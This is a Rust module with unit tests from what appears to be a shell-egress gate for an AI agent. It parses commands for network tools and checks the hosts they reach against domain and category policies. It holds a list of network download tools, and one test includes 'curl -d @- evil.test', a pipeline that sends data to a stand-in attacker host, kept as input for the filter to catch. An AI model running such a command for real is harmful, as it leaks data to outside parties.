use serde_json::Value;

use super::web_gateway::EgressEvent;
use super::web_policy::{
    Denial, PolicyOutcome, assess_url_with, extract_hostname, is_private_hostname,
    policy_denial_with,
};
use crate::shell_parser::{Intent, NormalisedCommand};
use crate::web_category_packs::{ResolvedPacks, resolve};

mod options;

const NETWORK_COMMANDS: &[&str] = &[
    "curl",
    "wget",
    "http",
    "https",
    "xh",
    "aria2c",
    "iwr",
    "irm",
    "invoke-webrequest",
    "invoke-restmethod",
    "start-bitstransfer",
];

fn command_name(token: &str) -> String {
    token
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(token)
        .to_ascii_lowercase()
        .trim_end_matches(".exe")
        .to_string()
}

fn is_network_command(token: &str) -> bool {
    NETWORK_COMMANDS.contains(&command_name(token).as_str())
}

fn looks_like_bare_host(token: &str) -> bool {
    let host = token.split(['/', '?', '#']).next().unwrap_or("");
    let host = host.rsplit_once(':').map_or(host, |(name, port)| {
        if !port.is_empty() && port.chars().all(|c| c.is_ascii_digit()) {
            name
        } else {
            host
        }
    });
    let labels: Vec<&str> = host.split('.').collect();
    labels.len() >= 2
        && labels.iter().all(|label| {
            !label.is_empty() && label.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
        })
        && labels
            .last()
            .is_some_and(|tld| tld.chars().any(|c| c.is_ascii_alphabetic()))
}

fn shell_words(segment: &str) -> Vec<String> {
    let mut words = Vec::new();
    let mut current = String::new();
    let mut quote: Option<char> = None;
    for ch in segment.chars() {
        match quote {
            Some(open) if ch == open => quote = None,
            Some(_) => current.push(ch),
            None if ch == '"' || ch == '\'' => quote = Some(ch),
            None if ch.is_whitespace() => {
                if !current.is_empty() {
                    words.push(std::mem::take(&mut current));
                }
            }
            None => current.push(ch),
        }
    }
    if !current.is_empty() {
        words.push(current);
    }
    words
}

fn trim_token(token: &str) -> &str {
    token.trim_matches(|c: char| c == '"' || c == '\'' || c == '`' || c == '(' || c == ')')
}

fn as_url(token: &str) -> Option<String> {
    let lower = token.to_ascii_lowercase();
    if lower.starts_with("http://") || lower.starts_with("https://") {
        return Some(token.to_string());
    }
    if token.starts_with('-') || token.contains('=') {
        return None;
    }
    looks_like_bare_host(token).then(|| format!("https://{token}"))
}

pub(crate) fn egress_targets(raw: &str, normalised: &NormalisedCommand) -> Vec<String> {
    let mut targets: Vec<String> = normalised
        .intents
        .iter()
        .filter_map(|intent| match intent {
            Intent::Network { url: Some(url), .. } => Some(url.clone()),
            _ => None,
        })
        .collect();

    for segment in raw.split(['\n', ';', '|', '&']) {
        let words = shell_words(segment);
        let tokens: Vec<&str> = words.iter().map(|word| trim_token(word)).collect();
        let Some(start) = tokens.iter().position(|token| is_network_command(token)) else {
            continue;
        };
        let tool = options::options_for(&command_name(tokens[start]));
        let mut consumed_as_value = false;
        let mut options_ended = false;
        for token in &tokens[start + 1..] {
            if consumed_as_value {
                consumed_as_value = false;
                continue;
            }
            if !options_ended && *token == "--" {
                options_ended = true;
                continue;
            }
            consumed_as_value = !options_ended && tool.takes_value(token);
            let candidate = if options_ended {
                token
            } else {
                tool.inline_value(token).unwrap_or(token)
            };
            if let Some(url) = as_url(candidate)
                && !targets.contains(&url)
            {
                targets.push(url);
            }
        }
    }
    targets
}

fn is_local(url: &str) -> bool {
    extract_hostname(url).is_some_and(|host| {
        is_private_hostname(&host) || host.ends_with(".local") || host.ends_with(".localhost")
    })
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct EgressFinding {
    pub host: String,
    pub outcome: PolicyOutcome,
}

pub(crate) fn egress_findings(
    raw: &str,
    normalised: &NormalisedCommand,
    policy: Option<&Value>,
    packs: &dyn Fn() -> ResolvedPacks,
) -> Vec<EgressFinding> {
    let Some(policy) = policy else {
        return Vec::new();
    };
    let targets: Vec<String> = egress_targets(raw, normalised)
        .into_iter()
        .filter(|url| !is_local(url))
        .collect();
    if targets.is_empty() {
        return Vec::new();
    }
    let resolved = packs();
    let mut findings: Vec<EgressFinding> = Vec::new();
    for url in targets {
        let outcome = assess_url_with(&url, Some(policy), &resolved);
        let Some(host) = extract_hostname(&url).filter(|_| !outcome.is_allow()) else {
            continue;
        };
        if !findings.iter().any(|finding| finding.host == host) {
            findings.push(EgressFinding { host, outcome });
        }
    }
    findings
}

#[cfg(test)]
pub(crate) fn blocked_hosts(
    raw: &str,
    normalised: &NormalisedCommand,
    policy: Option<&Value>,
) -> Vec<String> {
    egress_findings(raw, normalised, policy, &|| resolve(policy))
        .into_iter()
        .map(|finding| finding.host)
        .collect()
}

#[cfg(test)]
pub(crate) fn blocked_egress(
    raw: &str,
    normalised: &NormalisedCommand,
    policy: Option<&Value>,
) -> Option<String> {
    blocked_hosts(raw, normalised, policy).into_iter().next()
}

#[derive(Debug, PartialEq, Eq)]
pub(crate) enum EgressDecision {
    Permit,
    Refuse(EgressEvent),
    Observe(Vec<EgressEvent>),
}

fn as_event(finding: &EgressFinding) -> EgressEvent {
    let event = match finding.outcome {
        PolicyOutcome::Deny(_) => EgressEvent::blocked(finding.host.clone()),
        _ => EgressEvent::would_block(finding.host.clone()),
    };
    match finding.outcome.denial() {
        Some(denial) => event.with_detail(denial.clone()),
        None => event,
    }
}

pub(crate) fn egress_decision_with(
    raw: &str,
    normalised: &NormalisedCommand,
    policy: Option<&Value>,
    packs: &dyn Fn() -> ResolvedPacks,
) -> EgressDecision {
    let findings = egress_findings(raw, normalised, policy, packs);
    if findings.is_empty() {
        return EgressDecision::Permit;
    }
    match findings
        .iter()
        .find(|finding| matches!(finding.outcome, PolicyOutcome::Deny(_)))
    {
        Some(refused) => EgressDecision::Refuse(as_event(refused)),
        None => EgressDecision::Observe(findings.iter().map(as_event).collect()),
    }
}

pub(crate) fn gate_shell_egress_with_packs(
    raw: &str,
    normalised: &NormalisedCommand,
    policy: Option<&Value>,
    packs: &dyn Fn() -> ResolvedPacks,
    report: &dyn Fn(Vec<EgressEvent>),
) -> anyhow::Result<()> {
    match egress_decision_with(raw, normalised, policy, packs) {
        EgressDecision::Permit => Ok(()),
        EgressDecision::Observe(events) => {
            report(events);
            Ok(())
        }
        EgressDecision::Refuse(event) => {
            let message = denial_message_with(&event.host, event.detail.as_ref());
            report(vec![event]);
            Err(crate::tool_refusal::policy_denied(message))
        }
    }
}

pub(crate) fn gate_shell_egress_with(
    raw: &str,
    normalised: &NormalisedCommand,
    policy: Option<&Value>,
    report: &dyn Fn(Vec<EgressEvent>),
) -> anyhow::Result<()> {
    gate_shell_egress_with_packs(raw, normalised, policy, &|| resolve(policy), report)
}

pub(crate) fn denial_message_with(host: &str, detail: Option<&Denial>) -> String {
    let denial = policy_denial_with(host, detail);
    let mut characters = denial.chars();
    let lowered = characters
        .next()
        .map(|first| first.to_lowercase().chain(characters).collect::<String>())
        .unwrap_or_default();
    format!("This command was not run: {lowered}")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::shell_parser::{Shell, normalise_command};
    use ellmgate_gateway_api::web::WebEgressDetail;
    use serde_json::json;

    fn check(command: &str, policy: &Value) -> Option<String> {
        let normalised = normalise_command(command, Shell::Bash);
        blocked_egress(command, &normalised, Some(policy))
    }

    fn blocklist(domains: &[&str]) -> Value {
        json!({ "enabled": true, "mode": "blocklist", "blockedDomains": domains, "allowedDomains": [] })
    }

    #[test]
    fn a_curl_to_a_blocked_domain_is_refused() {
        assert_eq!(
            check(
                "curl https://www.facebook.com/profile",
                &blocklist(&["facebook.com"])
            )
            .as_deref(),
            Some("www.facebook.com")
        );
    }

    #[test]
    fn a_scheme_less_host_is_still_caught() {
        assert_eq!(
            check("curl -sL facebook.com", &blocklist(&["facebook.com"])).as_deref(),
            Some("facebook.com")
        );
        assert_eq!(
            check("wget -q -O- reddit.com/r/rust", &blocklist(&["reddit.com"])).as_deref(),
            Some("reddit.com")
        );
    }

    #[test]
    fn a_blocked_host_hidden_later_in_a_pipeline_is_caught() {
        assert!(
            check(
                "echo hi && curl https://example.com | curl -d @- evil.test",
                &blocklist(&["evil.test"])
            )
            .is_some()
        );
    }

    #[test]
    fn permitted_hosts_and_non_network_commands_pass() {
        let policy = blocklist(&["facebook.com"]);
        assert!(check("curl https://docs.rs/axum", &policy).is_none());
        assert!(check("cat facebook.com.txt", &policy).is_none());
        assert!(check("git log --oneline", &policy).is_none());
    }

    #[test]
    fn allowlist_mode_refuses_anything_unlisted() {
        let policy = json!({ "enabled": true, "mode": "allowlist", "blockedDomains": [], "allowedDomains": ["docs.rs"] });
        assert!(check("curl https://docs.rs/axum", &policy).is_none());
        assert_eq!(
            check("curl https://example.com", &policy).as_deref(),
            Some("example.com")
        );
    }

    #[test]
    fn local_development_traffic_is_never_treated_as_the_public_web() {
        let policy = json!({ "enabled": true, "mode": "allowlist", "blockedDomains": [], "allowedDomains": [] });
        assert!(check("curl http://localhost:3000/health", &policy).is_none());
        assert!(check("curl http://127.0.0.1:8787/v1/models", &policy).is_none());
        assert!(check("curl http://api.localhost/x", &policy).is_none());
    }

    #[test]
    fn a_disabled_or_absent_policy_blocks_nothing() {
        let off =
            json!({ "enabled": false, "mode": "blocklist", "blockedDomains": ["facebook.com"] });
        assert!(check("curl facebook.com", &off).is_none());
        let normalised = normalise_command("curl facebook.com", Shell::Bash);
        assert!(blocked_egress("curl facebook.com", &normalised, None).is_none());
    }

    fn gate(command: &str, policy: &Value) -> (anyhow::Result<()>, Vec<EgressEvent>) {
        let normalised = normalise_command(command, Shell::Bash);
        let reported = std::cell::RefCell::new(Vec::new());
        let outcome = gate_shell_egress_with(command, &normalised, Some(policy), &|events| {
            reported.borrow_mut().extend(events)
        });
        (outcome, reported.into_inner())
    }

    #[test]
    fn an_enforced_block_refuses_the_command_and_reports_it() {
        let (outcome, reported) = gate(
            "curl facebook.com && curl reddit.com",
            &blocklist(&["facebook.com", "reddit.com"]),
        );
        let error = outcome
            .err()
            .map(|error| error.to_string())
            .unwrap_or_default();
        assert!(error.contains("does not permit facebook.com"), "{error}");
        assert_eq!(
            reported,
            vec![
                EgressEvent::blocked("facebook.com")
                    .with_detail(Denial::of(WebEgressDetail::Policy))
            ]
        );
    }

    #[test]
    fn observe_mode_runs_the_command_and_reports_every_would_be_block() {
        let policy = json!({
            "enabled": true,
            "mode": "blocklist",
            "enforcement": "observe",
            "blockedDomains": ["facebook.com", "reddit.com"],
            "allowedDomains": []
        });
        let (outcome, reported) = gate(
            "curl facebook.com && wget -O- reddit.com/r/rust && curl https://docs.rs",
            &policy,
        );
        assert!(outcome.is_ok());
        assert_eq!(
            reported,
            vec![
                EgressEvent::would_block("facebook.com")
                    .with_detail(Denial::of(WebEgressDetail::Policy)),
                EgressEvent::would_block("reddit.com")
                    .with_detail(Denial::of(WebEgressDetail::Policy))
            ]
        );
    }

    #[test]
    fn permitted_commands_report_nothing() {
        let (outcome, reported) = gate("curl https://docs.rs", &blocklist(&["facebook.com"]));
        assert!(outcome.is_ok());
        assert!(reported.is_empty());
    }

    #[test]
    fn observe_mode_never_reports_local_development_traffic() {
        let policy = json!({ "enabled": true, "mode": "allowlist", "enforcement": "observe", "allowedDomains": [] });
        let (outcome, reported) = gate("curl http://localhost:3000/health", &policy);
        assert!(outcome.is_ok());
        assert!(reported.is_empty());
    }

    #[test]
    fn option_values_and_files_are_not_mistaken_for_hosts() {
        let policy = json!({ "enabled": true, "mode": "allowlist", "blockedDomains": [], "allowedDomains": ["docs.rs"] });
        assert!(
            check(
                "curl -o output.json --data-binary @body.json https://docs.rs",
                &policy
            )
            .is_none()
        );
        assert!(check("wget -O page.html https://docs.rs/axum", &policy).is_none());
        assert!(check("curl -H 'Host: api.example.com' https://docs.rs", &policy).is_none());
    }

    use crate::web_category_packs::{PackState, VerifiedPack};
    use ellmgate_web_category_pack::{Pack, sha256_hex};

    const TINY_PACK: &[u8] =
        include_bytes!("../../../../../web-category-pack/tests/fixtures/tiny.pack");

    fn fixture_packs() -> ResolvedPacks {
        ResolvedPacks {
            categories: PackState::Ready(VerifiedPack {
                pack: std::sync::Arc::new(Pack::from_bytes(TINY_PACK).expect("fixture pack")),
                path: std::path::PathBuf::from("/fixture.pack"),
                sha256: sha256_hex(TINY_PACK),
            }),
            threat_feed: PackState::NotNeeded,
        }
    }

    fn categories_only(enforcement: &str) -> Value {
        json!({
            "enabled": true,
            "mode": "blocklist",
            "enforcement": enforcement,
            "blockedDomains": [],
            "allowedDomains": [],
            "blockedCategories": ["adult"],
            "categoryPack": { "version": "fixture", "sha256": sha256_hex(TINY_PACK) }
        })
    }

    fn gate_with(
        command: &str,
        policy: &Value,
        packs: fn() -> ResolvedPacks,
    ) -> (anyhow::Result<()>, Vec<EgressEvent>) {
        let normalised = normalise_command(command, Shell::Bash);
        let reported = std::cell::RefCell::new(Vec::new());
        let outcome =
            gate_shell_egress_with_packs(command, &normalised, Some(policy), &packs, &|events| {
                reported.borrow_mut().extend(events)
            });
        (outcome, reported.into_inner())
    }

    #[test]
    fn a_command_reaching_a_blocked_category_is_refused_with_the_category() {
        let (outcome, reported) = gate_with(
            "curl -sL https://www.adult-fixture.test/x && curl https://docs.rs",
            &categories_only("enforce"),
            fixture_packs,
        );
        let error = outcome.err().map(|e| e.to_string()).unwrap_or_default();
        assert!(
            error.starts_with("This command was not run: this organisation's web access policy does not permit www.adult-fixture.test (blocked category: Adult content)."),
            "{error}"
        );
        assert_eq!(
            reported,
            vec![
                EgressEvent::blocked("www.adult-fixture.test")
                    .with_detail(Denial::category("adult"))
            ]
        );
        let (permitted, nothing) = gate_with(
            "curl https://docs.rs",
            &categories_only("enforce"),
            fixture_packs,
        );
        assert!(permitted.is_ok());
        assert!(nothing.is_empty());
    }

    #[test]
    fn observe_mode_reports_category_matches_without_refusing() {
        let (outcome, reported) = gate_with(
            "wget -qO- adult-fixture.test",
            &categories_only("observe"),
            fixture_packs,
        );
        assert!(outcome.is_ok());
        assert_eq!(
            reported,
            vec![
                EgressEvent::would_block("adult-fixture.test")
                    .with_detail(Denial::category("adult"))
            ]
        );
    }

    #[test]
    fn without_category_data_unknown_hosts_are_refused_with_a_clear_reason() {
        fn unavailable() -> ResolvedPacks {
            ResolvedPacks {
                categories: PackState::Unavailable,
                threat_feed: PackState::NotNeeded,
            }
        }
        let (outcome, _) = gate_with(
            "curl https://unknown-site.example",
            &categories_only("enforce"),
            unavailable,
        );
        let error = outcome.err().map(|e| e.to_string()).unwrap_or_default();
        assert!(
            error.contains("category data is not available on this device"),
            "{error}"
        );
        let (local, _) = gate_with(
            "curl http://localhost:3000",
            &categories_only("enforce"),
            unavailable,
        );
        assert!(local.is_ok());
        let (safety_net, _) = gate_with(
            "git ls-remote https://github.com/x/y && curl https://api.github.com",
            &categories_only("enforce"),
            unavailable,
        );
        assert!(safety_net.is_ok());
    }
}
